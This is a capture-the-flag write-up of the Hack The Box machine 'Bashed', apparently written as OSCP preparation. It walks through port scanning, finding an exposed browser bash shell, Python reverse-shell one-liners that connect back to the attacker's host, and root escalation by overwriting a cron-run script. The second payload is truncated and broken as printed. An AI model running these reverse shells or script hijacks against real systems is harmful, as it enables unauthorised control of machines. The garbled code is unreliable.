### HTB Bashed

![Title Pic](/Images/HTB10Bashed/pic1.png)

Welcome back.  It's been a bit but I'm back with a new one.  Still been focusing on my OSCP but back at it with some more writeups as I prep for my 2nd OSCP attempt.  This HTB machine is called "Bashed".  Fire it up on HTB and get started with our `nmap` stuff

```
┌──(kali㉿kali)-[~/HTB/Bashed]
└─$ nmap -p- -T4 10.129.41.231               
Starting Nmap 7.98 ( https://nmap.org ) at 2026-08-09 22:06 -0500
Nmap scan report for 10.129.41.231
Host is up (0.056s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 24.21 seconds
                                                                                                                                                                     
┌──(kali㉿kali)-[~/HTB/Bashed]
└─$ sudo nmap -sC -sV -p 80 10.129.41.231
[sudo] password for kali: 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-08-09 22:07 -0500
Nmap scan report for 10.129.41.231
Host is up (0.056s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Arrexel's Development Site
|_http-server-header: Apache/2.4.18 (Ubuntu)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.71 seconds
```

Incredibly simple, only thing it has is port 80, a website.  Let's check it out.

Looks like a phpbash site.  The dev made a tool and has it on this server.

![Site pic 1](/Images/HTB10Bashed/pic2.png)

![Site pic 2](/Images/HTB10Bashed/pic3.png)

Developing a bash window to use in the browser.  Nifty.  Let's keep looking around.  Let's do a directory search and see what we find.

`ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -u http://10.129.41.231/FUZZ -c -v`

We get a couple results and upon checking them out, we do see an interesting one, `/dev`.

![ffuf pic](/Images/HTB10Bashed/pic4.png)

Going to that site, we get a directory listing

![directory listing](/Images/HTB10Bashed/pic5.png) 

Interesting, looks like he's got the tool right here on his site.  Click on it and we're presented with a browser bash.

![browser bash](/Images/HTB10Bashed/pic6.png)

Well this is all sorts of fun.  And it doesn't really look like there is any restriction on what we can run in the browser, other than system restrictions such as sudo and the like.  We even have access to the user directory of arrexel and with it, the user flag!!

![user flag](/Images/HTB10Bashed/pic7.png)

Well that was easy lol.  Let's go ahead and get a shell and see about elevation.

`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.15.131",5555));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`

Run that with the listener going (`nc -nvlp 5555`) and now we have a shell.  Use `python -c 'import pty; pty.spawn("/bin/bash")'` to upgrade said shell.  Host and download linenum.sh and run it.  Remember to download it to a directory you can save to as www-data.

Sifting through that info, we notice that there is some stuff we can sudo as another user, scriptmanager.

![sudo -l output](/Images/HTB10Bashed/pic8.png)

Now that we know that, what can scriptmanager do or look at?

![ls -la output](/Images/HTB10Bashed/pic9.png)

Looks like this scriptmanager user has access to a folder called scripts.  Let's see what that has.

`sudo -u scriptmanager /bin/bash`

```
scriptmanager@bashed:/$ cd scripts
cd scripts
scriptmanager@bashed:/scripts$ ls -la
ls -la
total 16
drwxrwxr--  2 scriptmanager scriptmanager 4096 Jun  2  2022 .
drwxr-xr-x 23 root          root          4096 Jun  2  2022 ..
-rw-r--r--  1 scriptmanager scriptmanager   58 Dec  4  2017 test.py
-rw-r--r--  1 root          root            12 Aug  9 20:35 test.txt
```

Well now isn't that fun.  Looks like `test.txt` is written by `root`.  What does `test.py` do?

```
scriptmanager@bashed:/scripts$ cat test.py
cat test.py
f = open("test.txt", "w")
f.write("testing 123!")
f.close
```

```
scriptmanager@bashed:/scripts$ cat test.txt
cat test.txt
testing 123!
```

So looks like `test.py` is a simple test program that is run by root.  It writes the file `test.txt`.  If I remove the `test.txt` file or change its name, it shows back up shortly after, still owned by the `root` user.  That means that there is a cron job or something that is running `test.py` as root.  We can change that file and run things as root.

`scriptmanager@bashed:/scripts$ echo "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_ST.connect((\"10.10.15.131\",31337));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprall([\"/bin/sh\",\"-i\"]);" > test.py`

Start our listener and wait.  After a moment the cron job runs the python script and we're presented with a root shell.

![root flag](/Images/HTB10Bashed/pic10.png)

That was fun.  Nice simple one to get back into the swing of things!  Can't wait till the next one!!